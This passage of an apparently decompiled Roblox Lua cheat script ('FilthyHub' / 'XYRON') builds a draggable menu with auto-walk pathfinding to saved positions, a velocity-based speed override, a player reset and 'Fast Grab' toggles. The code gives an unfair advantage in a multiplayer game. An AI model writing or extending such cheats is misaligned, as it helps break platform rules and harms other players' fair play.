		return func25(arg1 + v1, arg2 + v1) and func25(arg1 - v1, arg2 - v1)
	end

	local function func27(arg1)
		if #arg1 <= 2 then
			return arg1
		end

		local tbl = {arg1[1]}
		local num = 1

		while num < #arg1 do
			local v1 = #arg1

			while v1 > num + 1 and not func26(tbl[#tbl], arg1[v1]) do
				v1 = v1 - 1
			end

			tbl[#tbl + 1] = arg1[v1]
			num = v1
		end

		return tbl
	end

	local function func28(arg1, arg2)
		local tbl = {arg1}
		local v1 = arg1
		local num = 0

		while (v1 - arg2).Magnitude > 3 and num < 100 do
			num = num + 1
			local Unit = (arg2 - v1).Unit
			local v2 = arg2 - v1
			local v3 = v1 + Unit * math.min(v2.Magnitude, 20)

			if func26(v1, v3) then
				tbl[#tbl + 1] = v3
				v1 = v3
			else
				local flag = false

				for _, v4 in ipairs(tbl10) do
					local v5 = v1 + v4 * 20
					if func26(v1, v5) then
						tbl[#tbl + 1] = v5
						v1 = v5
						flag = true
						break
					end
				end

				if not flag then
					local v6 = v1 + Vector3.new(0, 6, 0)
					tbl[#tbl + 1] = v6
					v1 = v6
				end
			end
		end

		tbl[#tbl + 1] = arg2
		return tbl
	end

	local function func29(arg1, arg2)
		if func26(arg1, arg2) then
			return {arg2}
		end

		local vector3 = Vector3.new(arg2.X, arg1.Y, arg2.Z)
		local Path = PathfindingService:CreatePath(
			{
				AgentRadius = 12,
				AgentHeight = 5,
				AgentCanJump = true,
				AgentJumpHeight = 10,
				AgentMaxSlope = 89
			}
		)
		local tbl = {arg1}

		if
			pcall(function()
				Path:ComputeAsync(Vector3.new(arg1.X, arg1.Y, arg1.Z), vector3)
			end)
				and Path.Status == Enum.PathStatus.Success
		then
			local v1 = arg1

			for _, waypoint in ipairs(Path:GetWaypoints()) do
				if (waypoint.Position - v1).Magnitude >= 8 then
					tbl[#tbl + 1] = waypoint.Position + Vector3.new(0, 4, 0)
					v1 = waypoint.Position
				end
			end

			tbl[#tbl + 1] = arg2 + Vector3.new(0, 4, 0)
			local v2 = func27(tbl)
			v2[#v2 + 1] = arg2
			return v2
		end

		return (func28(arg1, arg2))
	end

	local function func30(arg1, arg2)
		if not arg1 or not arg2 then
			return {}
		end

		if (arg1 - arg2).Magnitude < 2 then
			return {arg2}
		end

		local v1 = func29(arg1, arg2)

		if #v1 < 2 then
			return {arg2}
		end

		return v1
	end

	local tbl11 = {}
	local num2 = 1
	flag11 = false
	local v84

	function func31()
		flag11 = false

		if v84 then
			v84:Disconnect()
			v84 = nil
		end

		tbl11 = {}
		num2 = 1
		v79 = nil
		func19(false)
		Character = LocalPlayer.Character
		v2 = Character and Character:FindFirstChild("HumanoidRootPart")

		if v2 then
			local v1 = v2
			v1.Anchored = false
			v1.Velocity = Vector3.new(0, v1.Velocity.Y, 0)
			v1.AssemblyLinearVelocity = Vector3.zero
			v1.AssemblyAngularVelocity = Vector3.zero
		end
	end

	local function func32(arg1)
		Character = LocalPlayer.Character
		v1 = Character and Character:FindFirstChildOfClass("Humanoid")
		v2 = Character and Character:FindFirstChild("HumanoidRootPart")

		if not v2 or not v1 or v1.Health <= 0 then
			return
		end

		func19(false)
		v2.Anchored = false
		local Position = v2.Position

		if (Position - arg1).Magnitude <= 3 then
			func31()
			return
		end

		local v3 = func30(Position, arg1)
		tbl11 = #v3 < 2 and {arg1} or v3
		num2 = 1
		flag11 = true
		v79 = arg1
		task.spawn(func22)

		if v84 then
			v84:Disconnect()
			v84 = nil
		end

		v84 = RunService.Heartbeat:Connect(function()
			if not flag11 then
				return
			end

			Character = LocalPlayer.Character
			v1 = Character and Character:FindFirstChildOfClass("Humanoid")
			v2 = Character and Character:FindFirstChild("HumanoidRootPart")

			if not v2 or not v1 or v1.Health <= 0 then
				func31()
				return
			end

			v2.Anchored = false

			if v79 and (v2.Position - v79).Magnitude <= 3 then
				local v3 = v2
				v3.Velocity = Vector3.new(0, v3.Velocity.Y, 0)
				func31()
				return
			end

			if num2 > #tbl11 then
				local v4 = v2
				v4.Velocity = Vector3.new(0, v4.Velocity.Y, 0)
				func31()
				return
			end

			local Position = v2.Position
			local v5 = tbl11[num2]

			if (v5 - Position).Magnitude < (num2 >= #tbl11 and 3 or 8) then
				num2 = num2 + 1
				return
			end

			local v6 = flag3 and num1 or 16
			local unit = (v5 - Position).unit
			local v7 = v2
			v7.Velocity = Vector3.new(unit.X * v6, v7.Velocity.Y, unit.Z * v6)
		end)
	end

	function func33(arg1)
		if arg1 then
			func32(arg1)
		end
	end
end

local func34, func35, func36, filthyHubInstaReset, func37, func39, squircleBorderWrap, textLabel,
	textLabel1, textButton, textButton1, textButton2, frame1, frame2, textButton3, textButton4,
	frame5, scrollingFrame, func40, func41, v4, v5, v6, func42

do
	function func34()
		if not flag4 then
			return
		end
		if num4 == 1 then
			func33(vector3)
		elseif num4 == 2 then
			func33(vector31)
		end
	end

	function func35()
		if not v77 then
			return
		end

		local v1 = v77.Parent and v77.Parent:FindFirstChild("Humanoid")

		if not v1 then
			return
		end

		v1.Died:Connect(function()
			func19(false)
			func21()

			if v78 then
				v78:Disconnect()
				v78 = nil
			end

			func34()
		end)
	end

	pcall(function()
		for _, child in ipairs(LocalPlayer:WaitForChild("PlayerGui"):GetChildren()) do
			if child.Name == "FilthyHubInstaReset" then
				child:Destroy()
			end
		end
	end)

	function func36(parent, arg2, arg3)
		for _, child in ipairs(parent:GetChildren()) do
			if child:IsA("UIGradient") then
				child:Destroy()
			end
		end

		local uiGradient = Instance.new("UIGradient")
		local tbl = {}

		for i, v1 in ipairs(arg2) do
			table.insert(tbl, ColorSequenceKeypoint.new((i - 1) / (#arg2 - 1), v1))
		end

		uiGradient.Color = ColorSequence.new(tbl)
		uiGradient.Rotation = arg3 or 150
		uiGradient.Parent = parent
		return uiGradient
	end

	filthyHubInstaReset = Instance.new("ScreenGui")
	filthyHubInstaReset.Name = "XYRON_ALL_GEARS"
	filthyHubInstaReset.ResetOnSpawn = false
	filthyHubInstaReset.DisplayOrder = 999999
	filthyHubInstaReset.IgnoreGuiInset = true
	filthyHubInstaReset.Parent = LocalPlayer:WaitForChild("PlayerGui")
	function func37(character)
		if not character then
			return
		end

		local Head = character:WaitForChild("Head", 5)

		if not Head then
			return
		end

		local YoSpeed = Head:FindFirstChild("YoSpeed")

		if YoSpeed then
			YoSpeed:Destroy()
		end

		local yoSpeed = Instance.new("BillboardGui")
		yoSpeed.Name = "YoSpeed"
		yoSpeed.Size = UDim2.new(0, 180, 0, 34)
		yoSpeed.StudsOffset = Vector3.new(0, 1.6, 0)
		yoSpeed.AlwaysOnTop = true
		yoSpeed.Parent = Head
		local textLabel = Instance.new("TextLabel", yoSpeed)
		textLabel.Size = UDim2.new(1, 0, 1, 0)
		textLabel.BackgroundTransparency = 1
		textLabel.Text = tbl.HubName
		textLabel.Font = Enum.Font.GothamBlack
		textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
		textLabel.TextSize = 20
		textLabel.TextStrokeTransparency = 0.15
		textLabel.TextStrokeColor3 = Color3.fromRGB(5, 5, 5)
		func36(
			textLabel,
			{
				Color3.fromRGB(109, 109, 109),
				Color3.fromRGB(62, 62, 62),
				Color3.fromRGB(25, 25, 25),
				Color3.fromRGB(7, 7, 7)
			},
			90
		)
	end

	local function func38(name, text, position)
		local v1 = workspace:FindFirstChild(name)

		if v1 then
			v1:Destroy()
		end

		local part = Instance.new("Part")
		part.Name = name
		part.Size = Vector3.new(1, 1, 1)
		part.Position = position
		part.Anchored = true
		part.CanCollide = false
		part.Transparency = 1
		part.Parent = workspace
		local cartelGui = Instance.new("BillboardGui")
		cartelGui.Name = "CartelGui"
		cartelGui.Size = UDim2.new(0, 140, 0, 28)
		cartelGui.StudsOffset = Vector3.new(0, 2.2, 0)
		cartelGui.AlwaysOnTop = true
		cartelGui.Parent = part
		local textLabel = Instance.new("TextLabel", cartelGui)
		textLabel.Size = UDim2.new(1, 0, 1, 0)
		textLabel.BackgroundTransparency = 1
		textLabel.Text = text
		textLabel.Font = Enum.Font.GothamBlack
		textLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
		textLabel.TextSize = 18
		textLabel.TextStrokeTransparency = 0.15
		textLabel.TextStrokeColor3 = Color3.fromRGB(5, 5, 5)
		func36(
			textLabel,
			{
				Color3.fromRGB(109, 109, 109),
				Color3.fromRGB(62, 62, 62),
				Color3.fromRGB(25, 25, 25),
				Color3.fromRGB(7, 7, 7)
			},
			90
		)
	end

	func38("XYRONCartelPos1", "POS 1", vector32)
	func38("XYRONCartelPos2", "POS 2", vector33)

	function func39()
		if flag1 then
			return 36
		end

		if flag2 then
			return 210
		end

		return 115
	end

	squircleBorderWrap = Instance.new("Frame", filthyHubInstaReset)
	squircleBorderWrap.Name = "SquircleBorderWrap"
	squircleBorderWrap.Size = UDim2.new(0, 220, 0, 115)
	squircleBorderWrap.Position = UDim2.new(0.5, -110, 0.5, -57.5)

	if type(tbl2.hubPos) == "table" and tbl2.hubPos.xs ~= nil and tbl2.hubPos.xo ~= nil then
		squircleBorderWrap.Position = UDim2.new(
			tbl2.hubPos.xs,
			tbl2.hubPos.xo,
			tbl2.hubPos.ys or 0,
			tbl2.hubPos.yo or 0
		)
	end

	squircleBorderWrap.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	squircleBorderWrap.BorderSizePixel = 0
	squircleBorderWrap.Active = true
	squircleBorderWrap.Draggable = true
	squircleBorderWrap.ZIndex = 10
	local xyronMainShadow = Instance.new("Frame")
	xyronMainShadow.Name = "XYRON_MainShadow"
	xyronMainShadow.Size = squircleBorderWrap.Size
	xyronMainShadow.Position = UDim2.new(
		squircleBorderWrap.Position.X.Scale,
		squircleBorderWrap.Position.X.Offset + 5,
		squircleBorderWrap.Position.Y.Scale,
		squircleBorderWrap.Position.Y.Offset + 6
	)
	xyronMainShadow.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	xyronMainShadow.BackgroundTransparency = 0.38
	xyronMainShadow.BorderSizePixel = 0
	xyronMainShadow.ZIndex = 9
	xyronMainShadow.Parent = filthyHubInstaReset
	Instance.new("UICorner", xyronMainShadow).CornerRadius = UDim.new(0, 16)
	RunService.RenderStepped:Connect(function()
		if xyronMainShadow.Parent and squircleBorderWrap.Parent then
			xyronMainShadow.Size = squircleBorderWrap.Size
			xyronMainShadow.Position = UDim2.new(
				squircleBorderWrap.Position.X.Scale,
				squircleBorderWrap.Position.X.Offset + 5,
				squircleBorderWrap.Position.Y.Scale,
				squircleBorderWrap.Position.Y.Offset + 6
			)
		end
	end)
	Instance.new("UICorner", squircleBorderWrap).CornerRadius = UDim.new(0, 16)
	func36(
		squircleBorderWrap,
		{
			Color3.fromRGB(82, 82, 82),
			Color3.fromRGB(53, 53, 53),
			Color3.fromRGB(22, 22, 22),
			Color3.fromRGB(10, 10, 10)
		},
		150
	)
	local uiStroke = Instance.new("UIStroke", squircleBorderWrap)
	uiStroke.Color = Color3.fromRGB(73, 73, 73)
	uiStroke.Thickness = 1.5
	local squircleMainFrame = Instance.new("Frame", squircleBorderWrap)
	squircleMainFrame.Name = "SquircleMainFrame"
	squircleMainFrame.Size = UDim2.new(1, -2, 1, -2)
	squircleMainFrame.Position = UDim2.new(0, 1, 0, 1)
	squircleMainFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	squircleMainFrame.BorderSizePixel = 0
	squircleMainFrame.ClipsDescendants = true
	squircleMainFrame.Active = true
	squircleMainFrame.ZIndex = 11
	Instance.new("UICorner", squircleMainFrame).CornerRadius = UDim.new(0, 15)
	func36(
		squircleMainFrame,
		{
			Color3.fromRGB(9, 9, 9),
			Color3.fromRGB(7, 7, 7),
			Color3.fromRGB(4, 4, 4),
			Color3.fromRGB(2, 2, 2)
		},
		150
	)
	local frame = Instance.new("Frame", squircleMainFrame)
	frame.Size = UDim2.new(1, 0, 0, 36)
	frame.BackgroundTransparency = 1
	frame.Active = true
	frame.ZIndex = 13
	local flag12
	local Position
	local Position1
	frame.InputBegan:Connect(function(input)
		if
			input.UserInputType == Enum.UserInputType.MouseButton1
				or input.UserInputType == Enum.UserInputType.Touch
		then
			flag12 = true
			Position = input.Position
			Position1 = squircleBorderWrap.Position
		end
	end)
	UserInputService.InputChanged:Connect(function(input)
		if not flag12 then
			return
		end
		if
			input.UserInputType == Enum.UserInputType.MouseMovement
				or input.UserInputType == Enum.UserInputType.Touch
		then
			local v1 = input.Position - Position
			squircleBorderWrap.Position = UDim2.new(
				Position1.X.Scale,
				Position1.X.Offset + v1.X,
				Position1.Y.Scale,
				Position1.Y.Offset + v1.Y
			)
		end
	end)
	UserInputService.InputEnded:Connect(function(input)
		if
			input.UserInputType == Enum.UserInputType.MouseButton1
				or input.UserInputType == Enum.UserInputType.Touch
		then
			if flag12 then
				tbl2.hubPos = {
					xs = squircleBorderWrap.Position.X.Scale,
					xo = squircleBorderWrap.Position.X.Offset,
					ys = squircleBorderWrap.Position.Y.Scale,
					yo = squircleBorderWrap.Position.Y.Offset
				}
				func16()
			end
			flag12 = false
		end
	end)
	textLabel = Instance.new("TextLabel", frame)
	textLabel.Size = UDim2.new(1, -108, 0, 14)
	textLabel.Position = UDim2.new(0, 12, 0, 6)
	textLabel.BackgroundTransparency = 1
	textLabel.Text = tbl.HubName
	textLabel.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel.Font = Enum.Font.GothamBlack
	textLabel.TextSize = 12
	textLabel.TextXAlignment = Enum.TextXAlignment.Left
	textLabel.ZIndex = 14
	textLabel1 = Instance.new("TextLabel", frame)
	textLabel1.Size = UDim2.new(1, -108, 0, 11)
	textLabel1.Position = UDim2.new(0, 12, 0, 20)
	textLabel1.BackgroundTransparency = 1
	textLabel1.Text = tbl.SubTitle
	textLabel1.TextColor3 = Color3.fromRGB(100, 100, 100)
	textLabel1.Font = Enum.Font.GothamBold
	textLabel1.TextSize = 8
	textLabel1.TextXAlignment = Enum.TextXAlignment.Left
	textLabel1.ZIndex = 14
	textButton = Instance.new("TextButton", frame)
	textButton.Size = UDim2.new(0, 24, 0, 20)
	textButton.Position = UDim2.new(1, -62, 0.5, -10)
	textButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	textButton.Text = "−"
	textButton.TextColor3 = Color3.fromRGB(226, 226, 226)
	textButton.Font = Enum.Font.GothamBlack
	textButton.TextSize = 14
	textButton.ZIndex = 14
	Instance.new("UICorner", textButton).CornerRadius = UDim.new(0, 6)
	func36(textButton, {Color3.fromRGB(85, 85, 85), Color3.fromRGB(43, 43, 43)}, 135)
	Instance.new("UIStroke", textButton).Color = Color3.fromRGB(81, 81, 81)
	textButton1 = Instance.new("TextButton", frame)
	textButton1.Size = UDim2.new(0, 24, 0, 20)
	textButton1.Position = UDim2.new(1, -90, 0.5, -10)
	textButton1.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	textButton1.Text = "!"
	textButton1.TextColor3 = Color3.fromRGB(226, 226, 226)
	textButton1.Font = Enum.Font.GothamBlack
	textButton1.TextSize = 14
	textButton1.ZIndex = 14
	Instance.new("UICorner", textButton1).CornerRadius = UDim.new(0, 6)
	func36(textButton1, {Color3.fromRGB(85, 85, 85), Color3.fromRGB(43, 43, 43)}, 135)
	Instance.new("UIStroke", textButton1).Color = Color3.fromRGB(81, 81, 81)
	textButton2 = Instance.new("TextButton", frame)
	textButton2.Size = UDim2.new(0, 24, 0, 20)
	textButton2.Position = UDim2.new(1, -34, 0.5, -10)
	textButton2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	textButton2.Text = "x"
	textButton2.TextColor3 = Color3.fromRGB(226, 226, 226)
	textButton2.Font = Enum.Font.GothamBlack
	textButton2.TextSize = 14
	textButton2.ZIndex = 14
	Instance.new("UICorner", textButton2).CornerRadius = UDim.new(0, 6)
	func36(textButton2, {Color3.fromRGB(85, 85, 85), Color3.fromRGB(43, 43, 43)}, 135)
	Instance.new("UIStroke", textButton2).Color = Color3.fromRGB(81, 81, 81)
	frame1 = Instance.new("Frame", squircleMainFrame)
	frame1.Size = UDim2.new(1, -20, 1, -44)
	frame1.Position = UDim2.new(0, 10, 0, 38)
	frame1.BackgroundTransparency = 1
	frame1.ZIndex = 13
	frame2 = Instance.new("Frame", frame1)
	frame2.Size = UDim2.new(1, 0, 0, 62)
	frame2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	frame2.BorderSizePixel = 0
	frame2.ZIndex = 14
	Instance.new("UICorner", frame2).CornerRadius = UDim.new(0, 11)
	func36(
		frame2,
		{Color3.fromRGB(9, 9, 9), Color3.fromRGB(5, 5, 5), Color3.fromRGB(2, 2, 2)},
		110
	)
	Instance.new("UIStroke", frame2).Color = Color3.fromRGB(49, 49, 49)
	local frame3 = Instance.new("Frame", frame2)
	frame3.Size = UDim2.new(1, -16, 0, 24)
	frame3.Position = UDim2.new(0, 8, 0, 5)
	frame3.BackgroundTransparency = 1
	frame3.ZIndex = 15
	local textLabel2 = Instance.new("TextLabel", frame3)
	textLabel2.Size = UDim2.new(0.55, 0, 1, 0)
	textLabel2.BackgroundTransparency = 1
	textLabel2.Text = "RESET PLAYER"
	textLabel2.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel2.Font = Enum.Font.GothamBlack
	textLabel2.TextSize = 11
	textLabel2.TextXAlignment = Enum.TextXAlignment.Left
	textLabel2.ZIndex = 15
	textButton3 = Instance.new("TextButton", frame3)
	textButton3.Size = UDim2.new(0, 58, 0, 18)
	textButton3.Position = UDim2.new(1, -58, 0.5, -9)
	textButton3.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	textButton3.Text = v76 and "[ " .. v76.Name .. " ]" or "[ NONE ]"
	textButton3.TextColor3 = Color3.fromRGB(85, 85, 85)
	textButton3.Font = Enum.Font.GothamBlack
	textButton3.TextSize = 9
	textButton3.ZIndex = 15
	Instance.new("UICorner", textButton3).CornerRadius = UDim.new(0, 5)
	Instance.new("UIStroke", textButton3).Color = Color3.fromRGB(49, 49, 49)
	local frame4 = Instance.new("Frame", frame2)
	frame4.Size = UDim2.new(1, -16, 0, 24)
	frame4.Position = UDim2.new(0, 8, 0, 32)
	frame4.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	frame4.ZIndex = 15
	Instance.new("UICorner", frame4).CornerRadius = UDim.new(0, 6)
	textButton4 = Instance.new("TextButton", frame4)
	textButton4.Size = UDim2.new(1, 0, 1, 0)
	textButton4.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	textButton4.Text = "GO! RESET"
	textButton4.TextColor3 = Color3.fromRGB(0, 0, 0)
	textButton4.Font = Enum.Font.GothamBlack
	textButton4.TextSize = 10
	textButton4.ZIndex = 16
	Instance.new("UICorner", textButton4).CornerRadius = UDim.new(0, 6)
	func36(textButton4, {Color3.fromRGB(149, 149, 149), Color3.fromRGB(106, 106, 106)}, 135)
	frame5 = Instance.new("Frame", frame1)
	frame5.Size = UDim2.new(1, 0, 1, 0)
	frame5.BackgroundTransparency = 1
	frame5.Visible = false
	frame5.ZIndex = 14
	scrollingFrame = Instance.new("ScrollingFrame", frame5)
	scrollingFrame.Size = UDim2.new(1, 0, 1, 0)
	scrollingFrame.BackgroundTransparency = 1
	scrollingFrame.BorderSizePixel = 0
	scrollingFrame.ScrollBarThickness = 2
	scrollingFrame.ScrollBarImageColor3 = Color3.fromRGB(57, 57, 57)
	scrollingFrame.ScrollBarImageTransparency = 0.35
	scrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	scrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
	scrollingFrame.ZIndex = 15
	scrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
	pcall(function()
		scrollingFrame.VerticalScrollBarInset = Enum.ScrollBarInset.None
		scrollingFrame.HorizontalScrollBarInset = Enum.ScrollBarInset.None
	end)
	local uiPadding = Instance.new("UIPadding", scrollingFrame)
	uiPadding.PaddingTop = UDim.new(0, 2)
	uiPadding.PaddingBottom = UDim.new(0, 2)

	function func40(arg1, arg2, arg3)
		local frame = Instance.new("Frame", arg1)
		frame.Size = UDim2.new(1, -10, 0, arg3)
		frame.Position = UDim2.new(0, 3, 0, arg2)
		frame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		frame.BorderSizePixel = 0
		frame.ZIndex = 16
		Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 10)
		func36(
			frame,
			{Color3.fromRGB(9, 9, 9), Color3.fromRGB(5, 5, 5), Color3.fromRGB(2, 2, 2)},
			110
		)
		local uiStroke = Instance.new("UIStroke", frame)
		uiStroke.Color = Color3.fromRGB(49, 49, 49)
		uiStroke.Thickness = 1.2
		return frame
	end

	function func41(arg1, position)
		local frame = Instance.new("Frame", arg1)
		frame.Size = UDim2.new(0, 36, 0, 18)
		frame.Position = position
		frame.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
		frame.BorderSizePixel = 0
		frame.ZIndex = 17
		Instance.new("UICorner", frame).CornerRadius = UDim.new(1, 0)
		Instance.new("UIStroke", frame).Color = Color3.fromRGB(49, 49, 49)
		local frame1 = Instance.new("Frame", frame)
		frame1.Size = UDim2.new(0, 14, 0, 14)
		frame1.Position = UDim2.new(0, 2, 0.5, -7)
		frame1.BackgroundColor3 = Color3.fromRGB(85, 85, 85)
		frame1.BorderSizePixel = 0
		frame1.ZIndex = 18
		Instance.new("UICorner", frame1).CornerRadius = UDim.new(1, 0)
		local textButton = Instance.new("TextButton", frame)
		textButton.Size = UDim2.new(1, 0, 1, 0)
		textButton.BackgroundTransparency = 1
		textButton.Text = ""
		textButton.ZIndex = 19
		return frame, frame1, textButton
	end

	function setSwitchVisual(arg1, arg2, arg3, arg4)
		if not arg1 or not arg2 then
			return
		end

		local v1 = arg3 and Color3.fromRGB(16, 16, 16) or Color3.fromRGB(2, 2, 2)
		local v2 = arg3 and UDim2.new(1, -16, 0.5, -7) or UDim2.new(0, 2, 0.5, -7)

		if arg4 then
			arg1.BackgroundColor3 = v1
			arg2.Position = v2
			return
		end

		TweenService:Create(
			arg1,
			TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
			{BackgroundColor3 = v1}
		)
			:Play()
		TweenService:Create(
			arg2,
			TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
			{Position = v2}
		)
			:Play()
	end

	local v3 = func40(scrollingFrame, 0, 56)
	local textLabel3 = Instance.new("TextLabel", v3)
	textLabel3.Size = UDim2.new(0, 90, 0, 20)
	textLabel3.Position = UDim2.new(0, 8, 0, 4)
	textLabel3.BackgroundTransparency = 1
	textLabel3.Text = "Auto Walk"
	textLabel3.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel3.Font = Enum.Font.GothamBold
	textLabel3.TextSize = 12
	textLabel3.TextXAlignment = Enum.TextXAlignment.Left
	textLabel3.ZIndex = 17
	v4, v5, v6 = func41(v3, UDim2.new(1, -46, 0, 5))
	local textButton5 = Instance.new("TextButton", v3)
	textButton5.Size = UDim2.new(0.46, 0, 0, 22)
	textButton5.Position = UDim2.new(0, 8, 0, 28)
	textButton5.BackgroundColor3 = color
	textButton5.Text = "[ POS 1 ]"
	textButton5.TextColor3 = color2
	textButton5.Font = Enum.Font.GothamBlack
	textButton5.TextSize = 11
	textButton5.ZIndex = 17
	Instance.new("UICorner", textButton5).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", textButton5).Color = Color3.fromRGB(49, 49, 49)
	local textButton6 = Instance.new("TextButton", v3)
	textButton6.Size = UDim2.new(0.46, 0, 0, 22)
	textButton6.Position = UDim2.new(0.52, 0, 0, 28)
	textButton6.BackgroundColor3 = color
	textButton6.Text = "[ POS 2 ]"
	textButton6.TextColor3 = color2
	textButton6.Font = Enum.Font.GothamBlack
	textButton6.TextSize = 11
	textButton6.ZIndex = 17
	Instance.new("UICorner", textButton6).CornerRadius = UDim.new(0, 6)
	Instance.new("UIStroke", textButton6).Color = Color3.fromRGB(49, 49, 49)

	function func42()
		if num4 == 1 then
			textButton5.BackgroundColor3 = color1
			textButton5.TextColor3 = color3
			textButton6.BackgroundColor3 = color
			textButton6.TextColor3 = color2
		elseif num4 == 2 then
			textButton6.BackgroundColor3 = color1
			textButton6.TextColor3 = color3
			textButton5.BackgroundColor3 = color
			textButton5.TextColor3 = color2
		else
			textButton5.BackgroundColor3 = color
			textButton5.TextColor3 = color2
			textButton6.BackgroundColor3 = color
			textButton6.TextColor3 = color2
		end
	end

	v6.MouseButton1Click:Connect(function()
		flag4 = not flag4
		local v1 = flag4
		setSwitchVisual(v4, v5, v1)

		if not v1 then
			func31()
		end

		func16()
	end)
	textButton5.MouseButton1Click:Connect(function()
		num4 = 1
		func42()

		if flag4 and flag11 then
			func33(vector3)
		end
	end)
	textButton6.MouseButton1Click:Connect(function()
		num4 = 2
		func42()

		if flag4 and flag11 then
			func33(vector31)
		end
	end)
end

local v8, v9, v10, v13, v14, v15

do
	local v7 = func40(scrollingFrame, 62, 36)
	local textLabel4 = Instance.new("TextLabel", v7)
	textLabel4.Size = UDim2.new(0, 48, 1, 0)
	textLabel4.Position = UDim2.new(0, 8, 0, 0)
	textLabel4.BackgroundTransparency = 1
	textLabel4.Text = "Speed"
	textLabel4.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel4.Font = Enum.Font.GothamBold
	textLabel4.TextSize = 12
	textLabel4.TextXAlignment = Enum.TextXAlignment.Left
	textLabel4.ZIndex = 17
	local textBox = Instance.new("TextBox", v7)
	textBox.Size = UDim2.new(0, 52, 0, 20)
	textBox.Position = UDim2.new(0, 56, 0.5, -10)
	textBox.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	textBox.Text = tostring(num1)
	textBox.TextColor3 = Color3.fromRGB(190, 190, 190)
	textBox.Font = Enum.Font.GothamBold
	textBox.TextSize = 11
	textBox.BorderSizePixel = 0
	textBox.ClearTextOnFocus = false
	textBox.ZIndex = 17
	Instance.new("UICorner", textBox).CornerRadius = UDim.new(0, 4)
	Instance.new("UIStroke", textBox).Color = Color3.fromRGB(49, 49, 49)
	v8, v9, v10 = func41(v7, UDim2.new(1, -46, 0.5, -9))
	v10.MouseButton1Click:Connect(function()
		flag3 = not flag3
		setSwitchVisual(v8, v9, flag3)
		func16()
	end)
	textBox.FocusLost:Connect(function()
		local num = tonumber(textBox.Text)
		if num and num > 0 then
			num1 = num
			func16()
		else
			textBox.Text = tostring(num1)
		end
	end)
	local v11 = func40(scrollingFrame, 104, 36)
	local textLabel5 = Instance.new("TextLabel", v11)
	textLabel5.Size = UDim2.new(0, 70, 1, 0)
	textLabel5.Position = UDim2.new(0, 8, 0, 0)
	textLabel5.BackgroundTransparency = 1
	textLabel5.Text = "Transporte"
	textLabel5.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel5.Font = Enum.Font.GothamBold
	textLabel5.TextSize = 11
	textLabel5.TextXAlignment = Enum.TextXAlignment.Left
	textLabel5.ZIndex = 17
	local textButton7 = Instance.new("TextButton", v11)
	textButton7.Size = UDim2.new(0, 20, 0, 20)
	textButton7.Position = UDim2.new(0, 76, 0.5, -10)
	textButton7.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	textButton7.Text = "<"
	textButton7.TextColor3 = Color3.fromRGB(190, 190, 190)
	textButton7.Font = Enum.Font.GothamBlack
	textButton7.TextSize = 13
	textButton7.ZIndex = 17
	Instance.new("UICorner", textButton7).CornerRadius = UDim.new(0, 4)
	Instance.new("UIStroke", textButton7).Color = Color3.fromRGB(49, 49, 49)
	local textLabel6 = Instance.new("TextLabel", v11)
	textLabel6.Size = UDim2.new(0, 62, 1, 0)
	textLabel6.Position = UDim2.new(0, 98, 0, 0)
	textLabel6.BackgroundTransparency = 1
	textLabel6.Text = tbl1[num]
	textLabel6.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel6.Font = Enum.Font.GothamBold
	textLabel6.TextSize = 10
	textLabel6.TextXAlignment = Enum.TextXAlignment.Center
	textLabel6.ZIndex = 17
	local textButton8 = Instance.new("TextButton", v11)
	textButton8.Size = UDim2.new(0, 20, 0, 20)
	textButton8.Position = UDim2.new(1, -28, 0.5, -10)
	textButton8.BackgroundColor3 = Color3.fromRGB(2, 2, 2)
	textButton8.Text = ">"
	textButton8.TextColor3 = Color3.fromRGB(190, 190, 190)
	textButton8.Font = Enum.Font.GothamBlack
	textButton8.TextSize = 13
	textButton8.ZIndex = 17
	Instance.new("UICorner", textButton8).CornerRadius = UDim.new(0, 4)
	Instance.new("UIStroke", textButton8).Color = Color3.fromRGB(49, 49, 49)
	textButton7.MouseButton1Click:Connect(function()
		num = num - 1

		if num < 1 then
			num = #tbl1
		end

		textLabel6.Text = tbl1[num]
		func16()

		if flag11 then
			task.spawn(func22)
		end
	end)
	textButton8.MouseButton1Click:Connect(function()
		num = num + 1

		if num > #tbl1 then
			num = 1
		end

		textLabel6.Text = tbl1[num]
		func16()

		if flag11 then
			task.spawn(func22)
		end
	end)
	local v12 = func40(scrollingFrame, 146, 56)
	local textLabel7 = Instance.new("TextLabel", v12)
	textLabel7.Size = UDim2.new(0, 90, 0, 20)
	textLabel7.Position = UDim2.new(0, 8, 0, 4)
	textLabel7.BackgroundTransparency = 1
	textLabel7.Text = "Fast Grab"
	textLabel7.TextColor3 = Color3.fromRGB(190, 190, 190)
	textLabel7.Font = Enum.Font.GothamBold
	textLabel7.TextSize = 12
	textLabel7.TextXAlignment = Enum.TextXAlignment.Left
	textLabel7.ZIndex = 17
	v13, v14, v15 = func41(v12, UDim2.new(1, -46, 0, 5))
	local textLabel8 = Instance.new("TextLabel", v12)
	textLabel8.Size = UDim2.new(0, 34, 0, 16)
	textLabel8.Position = UDim2.new(0, 8, 0, 30)
	textLabel8.BackgroundTransparency = 1
